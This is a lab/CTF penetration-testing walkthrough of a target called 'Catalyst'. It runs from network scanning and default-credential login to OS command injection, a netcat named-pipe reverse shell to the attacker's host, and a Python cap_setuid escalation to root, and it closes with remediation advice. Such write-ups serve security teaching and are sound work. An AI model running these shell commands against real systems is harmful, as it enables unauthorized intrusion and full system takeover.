# Catalyst — Penetration Testing Walkthrough

A step-by-step penetration testing walkthrough of a vulnerable target machine ("Catalyst"), covering reconnaissance, enumeration, web directory brute-forcing, authenticated access abuse, OS command injection, reverse shell access, and Linux privilege escalation to root.

> **Disclaimer:** This writeup documents a penetration test performed in an authorized lab/CTF environment. All techniques described are for educational purposes and authorized security testing only. Do not use these techniques against systems you do not own or do not have explicit written permission to test.

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Port Scanning (Nmap)](#2-port-scanning-nmap)
3. [Web Enumeration](#3-web-enumeration)
4. [Directory Brute-Forcing (dirb)](#4-directory-brute-forcing-dirb)
5. [Gaining Authenticated Access](#5-gaining-authenticated-access)
6. [OS Command Injection](#6-os-command-injection)
7. [Reverse Shell](#7-reverse-shell)
8. [Privilege Escalation](#8-privilege-escalation)
9. [Summary](#9-summary)

---

## 1. Reconnaissance

The engagement starts with host discovery on the local network using `arp-scan` to identify all devices connected to the same local network segment.

\```bash
arp-scan --localnet
\```

![arp-scan localnet discovery](images/01-arp-scan.png)

## 2. Port Scanning (Nmap)

With the target host identified (`10.0.2.19`), **Nmap** is used to discover open ports, running services, and potential vulnerabilities.

\```bash
nmap -sCV -p- 10.0.2.19
\```

![Nmap scan against 10.0.2.19](images/02-nmap-scan.png)

**Results:**

\```
Nmap scan report for 10.0.2.19
Host is up (0.00089s latency).
Not shown: 995 closed tcp ports (reset)

PORT     STATE SERVICE
22/tcp   open  ssh
4444/tcp open  krb524
4445/tcp open  upnotifyp
5000/tcp open  upnp
8000/tcp open  http-alt
\```

![Open ports detail](images/03-nmap-port-results.png)

Port `8000/tcp` is running a web application, which becomes the primary attack surface for this assessment.

## 3. Web Enumeration

Browsing to the web service running on port 8000 confirms an active web application.

\```
http://10.0.2.19:8000/
\```

![Web application homepage](images/04-web-app-homepage.png)

## 4. Directory Brute-Forcing (dirb)

**dirb** is used to brute-force hidden directories and files on the web server that aren't linked from the homepage.

\```bash
dirb http://10.0.2.19:8000/
\```

![dirb directory brute-force results](images/05-dirb-directory-bruteforce.png)

This uncovers several interesting endpoints, including `/login`, `/manage`, and `/development`.

## 5. Gaining Authenticated Access

The `/login` endpoint is reachable, and default/weak credentials grant access:

\```
http://10.0.2.19:8000/login
Credentials: admin / admin123
\```

![Login page](images/06-login-page.png)

Once authenticated, the `/manage` endpoint exposes a user-management panel that can view and manage all application users.

\```
http://10.0.2.19:8000/manage
\```

![Manage users page](images/07-manage-users-page.png)

## 6. OS Command Injection

The `/development` endpoint is found to be vulnerable to **OS Command Injection**, allowing arbitrary commands to be executed on the underlying host via the web application.

\```
http://10.0.2.19:8000/development

whoami
id
\```

![Command injection: whoami / id output](images/08-command-injection-whoami-id.png)

## 7. Reverse Shell

The command injection vulnerability is leveraged to establish a **reverse shell** back to the attacking machine using a classic `netcat` named-pipe technique:

\```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.2.18 8080 > /tmp/f
\```

![Netcat reverse shell established](images/09-netcat-reverse-shell.png)

This provides an initial, low-privileged foothold on the target system.

## 8. Privilege Escalation

With initial access obtained, Linux capabilities are enumerated to look for privilege escalation opportunities:

\```bash
getcap -r / 2>/dev/null
\```

This reveals that `/usr/bin/python3.13` has the `cap_setuid=ep` capability set — meaning the binary can set the user ID of the process, which can be abused to escalate privileges:

\```bash
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
\```

![Privilege escalation to root via Python setuid capability](images/10-privilege-escalation-root.png)

This spawns a root shell, completing full compromise of the target host.

## 9. Summary

| Stage | Technique | Tool(s) |
|---|---|---|
| Host Discovery | Local network ARP sweep | `arp-scan` |
| Port Scanning | Full TCP port + service/version scan | `nmap` |
| Web Enumeration | Directory/file brute-forcing | `dirb` |
| Initial Access | Default/weak credentials on `/login` | Browser |
| Privilege Abuse | Exposed admin panel (`/manage`) | Browser |
| Exploitation | OS command injection on `/development` | Browser |
| Foothold | Reverse shell via named pipe | `netcat` (`nc`) |
| Privilege Escalation | Abused `cap_setuid` on `python3` binary | `getcap`, `python3` |

**Key findings / remediation recommendations:**

- **Weak/default credentials** (`admin:admin123`) should be replaced with strong, unique credentials and MFA where possible.
- **Unauthenticated/under-protected endpoints** (`/manage`, `/development`) should enforce proper authentication and authorization checks.
- **OS command injection** on the `/development` endpoint must be remediated by avoiding shell invocation of user input entirely, or by strict input validation/allow-listing and using parameterized/library APIs instead of shell commands.
- **Excess Linux capabilities** (`cap_setuid` on an interpreter binary like `python3`) should never be granted, as they allow any user able to invoke that binary to escalate to root. Audit and remove unnecessary capabilities with `getcap -r / 2>/dev/null` and `setcap -r <path>`.
- Network services should be reviewed and unused/unnecessary ports (e.g. `4444`, `4445`, `5000`) closed or firewalled.

---

*Images in this repository are screenshots captured during the assessment and are included for documentation purposes.*
